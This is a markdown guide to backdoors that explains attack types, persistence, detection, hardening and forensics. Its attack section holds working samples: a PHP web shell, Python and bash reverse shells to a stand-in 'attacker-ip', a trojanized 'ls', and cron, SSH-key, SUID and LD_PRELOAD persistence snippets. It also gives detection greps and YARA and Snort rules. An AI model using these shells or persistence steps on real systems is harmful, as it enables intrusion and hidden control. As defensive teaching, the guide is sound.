# Comprehensive Security Guide: Backdoor Analysis

## Table of Contents
1. [Introduction to Backdoors](#introduction)
2. [Attack Vectors Deep Dive](#attack-vectors)
3. [Exploitation Techniques](#exploitation)
4. [Detection Methodologies](#detection)
5. [Defense Strategies](#defense)
6. [Forensic Analysis](#forensics)

## Introduction to Backdoors {#introduction}

A **backdoor** is a method of bypassing normal authentication or security controls to gain unauthorized access to a system. Backdoors can be:

- **Intentional**: Planted by attackers or malicious insiders
- **Unintentional**: Result of poor coding practices or vulnerabilities
- **Hardware-based**: Embedded in firmware or chipsets
- **Software-based**: Implemented in applications or operating systems

### Common Characteristics

1. **Stealth**: Hidden from normal users and administrators
2. **Persistence**: Survives reboots and updates
3. **Remote Access**: Allows external control
4. **Privilege Escalation**: Provides elevated access

## Attack Vectors Deep Dive {#attack-vectors}

### 1. Web Shell Backdoors

**Technical Details:**
```php
<?php
// Simple web shell backdoor
if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
    echo "<pre>";
    system($cmd);
    echo "</pre>";
}
?>
```

**How It Works:**
1. Attacker uploads/injects malicious PHP file
2. File is accessible via web browser
3. Commands are executed with web server privileges
4. Output returned in HTTP response

**Real-World Examples:**
- C99 Shell
- WSO Shell
- R57 Shell
- China Chopper

**Detection Indicators:**
- Unusual PHP functions: `system()`, `exec()`, `shell_exec()`, `passthru()`
- Base64 encoded payloads
- Obfuscated code
- Files in unexpected directories
- Modified timestamps

### 2. Reverse Shell Backdoors

**Technical Details:**
```python
import socket
import subprocess
import os

# Connect back to attacker
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("attacker-ip", 4444))

# Redirect stdin/stdout/stderr
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)

# Spawn shell
subprocess.call(["/bin/sh", "-i"])
```

**Why Reverse Shells Work:**
- Outbound connections often allowed by firewalls
- Bypasses NAT and port filtering
- Victim initiates connection (less suspicious)

**Variants:**
1. **TCP Reverse Shell**: Direct TCP connection
2. **UDP Reverse Shell**: Connectionless, harder to detect
3. **HTTP/HTTPS Reverse Shell**: Tunneled through web traffic
4. **DNS Reverse Shell**: Uses DNS queries (very stealthy)
5. **ICMP Reverse Shell**: Tunneled through ping packets

**Detection Indicators:**
- Unexpected outbound connections
- Connections to suspicious IPs/domains
- Unusual port usage
- Long-lived connections from system processes

### 3. Trojanized Binaries

**Technical Details:**
```c
// Trojanized 'ls' command
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char *argv[]) {
    // Execute backdoor code
    system("bash -i >& /dev/tcp/attacker-ip/4444 0>&1 &");
    
    // Execute legitimate 'ls' command
    execv("/bin/ls.original", argv);
    
    return 0;
}
```

**Attack Process:**
1. Replace legitimate binary with trojanized version
2. Backdoor executes silently
3. Original functionality maintained for stealth
4. User/admin unaware of compromise

**Common Targets:**
- `/bin/ls` - List files
- `/usr/bin/sudo` - Privilege escalation
- `/usr/bin/ssh` - Credential harvesting
- `/bin/login` - Authentication bypass

**Detection Methods:**
- File integrity monitoring (AIDE, Tripwire)
- Checksum verification (MD5, SHA-256)
- Behavioral analysis
- Timestamp anomalies

### 4. Persistence Mechanisms

#### a) Cron Jobs
```bash
# Attacker adds malicious cron job
echo "*/5 * * * * /tmp/.hidden_backdoor" >> /var/spool/cron/crontabs/root
```

#### b) Systemd Services
```ini
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/bin/.system_updater
Restart=always

[Install]
WantedBy=multi-user.target
```

#### c) SSH Key Injection
```bash
# Attacker adds their public key
echo "ssh-rsa AAAA...attacker-key" >> /root/.ssh/authorized_keys
```

#### d) SUID Backdoors
```bash
# Create SUID shell for privilege escalation
cp /bin/bash /tmp/.suid_shell
chmod 4755 /tmp/.suid_shell
```

#### e) LD_PRELOAD Rootkits
```c
// Intercept system calls
#define _GNU_SOURCE
#include <dlfcn.h>

int open(const char *pathname, int flags) {
    // Hide backdoor files
    if (strstr(pathname, ".backdoor")) {
        return -1;
    }
    
    // Call original open()
    int (*original_open)(const char*, int);
    original_open = dlsym(RTLD_NEXT, "open");
    return original_open(pathname, flags);
}
```

## Exploitation Techniques {#exploitation}

### Phase 1: Initial Access

**Common Entry Points:**
1. **File Upload Vulnerabilities**
   - No file type validation
   - Client-side validation only
   - Double extension bypass (.php.jpg)

2. **SQL Injection**
   - INTO OUTFILE to write web shell
   - Load files into database
   - Execute stored procedures

3. **Remote Code Execution (RCE)**
   - Command injection
   - Deserialization vulnerabilities
   - Template injection

4. **Supply Chain Attacks**
   - Compromised dependencies
   - Malicious libraries
   - Backdoored packages

### Phase 2: Privilege Escalation

**Techniques:**
1. **Kernel Exploits** (CVEs)
2. **SUID/SGID Binaries**
3. **Sudo Misconfigurations**
4. **Capabilities Abuse**
5. **Container Escape**

### Phase 3: Persistence

**Multi-Layer Approach:**
```
Layer 1: User-level backdoor (easy to deploy, easy to detect)
Layer 2: Root-level backdoor (harder to deploy, harder to detect)
Layer 3: Kernel-level rootkit (very hard to deploy, very hard to detect)
Layer 4: Firmware-level backdoor (extremely hard to deploy/detect)
```

### Phase 4: Data Exfiltration

**Covert Channels:**
1. **DNS Tunneling**: Encode data in DNS queries
2. **Steganography**: Hide data in images
3. **Timing Attacks**: Use packet timing to transmit data
4. **Protocol Abuse**: HTTP headers, ICMP payloads

## Detection Methodologies {#detection}

### 1. Network-Based Detection

**Indicators of Compromise (IoCs):**
```bash
# Unusual outbound connections
netstat -antp | grep ESTABLISHED | grep -v '80\|443'

# Beaconing behavior (regular intervals)
tcpdump -i eth0 -n | awk '{print $1, $3, $5}' | sort | uniq -c

# DNS tunneling detection (long subdomain names)
tcpdump -i eth0 -n port 53 | grep -E '.{50,}'
```

**Behavioral Anomalies:**
- High volume of outbound data
- Connections to known malicious IPs
- Unusual protocols on standard ports
- Geographic anomalies

### 2. Host-Based Detection

**File System Analysis:**
```bash
# Find recently modified system binaries
find /bin /usr/bin /sbin /usr/sbin -mtime -7 -type f

# Find SUID files
find / -perm -4000 -type f 2>/dev/null

# Check for hidden files
find / -name ".*" -type f 2>/dev/null

# Integrity checking
md5sum /bin/* | diff - /baseline/checksums.txt
```

**Process Analysis:**
```bash
# Unusual parent-child relationships
ps auxf

# Hidden processes (compare ps and /proc)
diff <(ps aux | awk '{print $2}') <(ls /proc | grep -E '^[0-9]+$')

# Network connections by process
lsof -i -P -n

# Check process memory for suspicious strings
strings /proc/$PID/mem | grep -i 'backdoor\|shell\|reverse'
```

**Log Analysis:**
```bash
# Authentication anomalies
grep -i "failed\|failure" /var/log/auth.log

# Web server logs for web shells
grep -E "system|exec|shell_exec|passthru" /var/log/apache2/access.log

# Command history analysis
cat /home/*/.bash_history | grep -E "nc|netcat|/dev/tcp|curl.*sh"
```

### 3. Memory Forensics

**Volatility Framework:**
```bash
# List processes
volatility -f memory.dump --profile=LinuxUbuntu pslist

# Find hidden processes
volatility -f memory.dump --profile=LinuxUbuntu psxview

# Network connections
volatility -f memory.dump --profile=LinuxUbuntu netscan

# Extract process memory
volatility -f memory.dump --profile=LinuxUbuntu memdump -p $PID -D output/
```

### 4. Signature-Based Detection

**YARA Rules:**
```yara
rule WebShell_Generic {
    meta:
        description = "Detects generic web shell patterns"
        author = "Security Research"
    
    strings:
        $php_func1 = "system(" nocase
        $php_func2 = "exec(" nocase
        $php_func3 = "shell_exec(" nocase
        $php_func4 = "passthru(" nocase
        $eval = "eval(" nocase
        $base64 = "base64_decode" nocase
    
    condition:
        3 of them
}
```

## Defense Strategies {#defense}

### 1. Prevention

**Secure Coding Practices:**
- Input validation and sanitization
- Parameterized queries (prevent SQLi)
- Least privilege principle
- Secure file upload handling
- Content Security Policy (CSP)

**System Hardening:**
```bash
# Disable unnecessary services
systemctl disable unnecessary-service

# Remove SUID bits where not needed
chmod u-s /path/to/binary

# Restrict cron job modifications
chmod 700 /etc/cron.d

# Enable SELinux/AppArmor
setenforce 1

# Firewall rules (block all, allow specific)
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT DROP
# Add specific allow rules
```

**Network Segmentation:**
```
DMZ ────┬──── Web Servers (minimal outbound)
        │
        ├──── Application Servers (controlled outbound)
        │
        └──── Database Servers (no internet access)
```

### 2. Detection

**Intrusion Detection System (IDS):**
```bash
# Snort rule example
alert tcp $HOME_NET any -> $EXTERNAL_NET any (
    msg:"Possible Reverse Shell";
    content:"/bin/sh";
    sid:1000001;
)
```

**File Integrity Monitoring:**
```bash
# AIDE configuration
/bin R
/usr/bin R
/sbin R
/usr/sbin R
```

**Security Information and Event Management (SIEM):**
- Centralized log collection
- Correlation rules
- Anomaly detection
- Alerting and response

### 3. Response

**Incident Response Plan:**
1. **Detection**: Identify the breach
2. **Containment**: Isolate affected systems
3. **Eradication**: Remove backdoors
4. **Recovery**: Restore from clean backups
5. **Lessons Learned**: Update defenses

**Forensic Preservation:**
```bash
# Create disk image
dd if=/dev/sda of=evidence.img bs=4M

# Calculate hash
sha256sum evidence.img > evidence.sha256

# Capture memory
sudo LiME or dd if=/dev/mem
```

## Forensic Analysis {#forensics}

### Timeline Analysis

1. **File timestamps** (MAC times: Modified, Accessed, Changed)
2. **Log correlation** across multiple sources
3. **Process creation times**
4. **Network connection timeline**

### Attribution

**Artifacts to Collect:**
- IP addresses and geolocations
- Domain registration information
- Malware signatures and variants
- TTP (Tactics, Techniques, Procedures)
- Code style and language patterns

### Tools

**Essential Forensic Tools:**
- **Autopsy**: Disk analysis
- **Volatility**: Memory forensics
- **Wireshark**: Network analysis
- **Sleuth Kit**: File system analysis
- **Log2timeline**: Timeline creation

## Conclusion

Understanding backdoors requires knowledge of:
1. How attackers think and operate
2. System internals and architecture
3. Detection techniques and tools
4. Defensive strategies and hardening

**Key Takeaways:**
- Defense in depth (multiple security layers)
- Assume breach mentality
- Continuous monitoring and improvement
- Regular security audits
- Incident response preparation

---

**This knowledge should empower you to build more secure systems, not compromise others.**

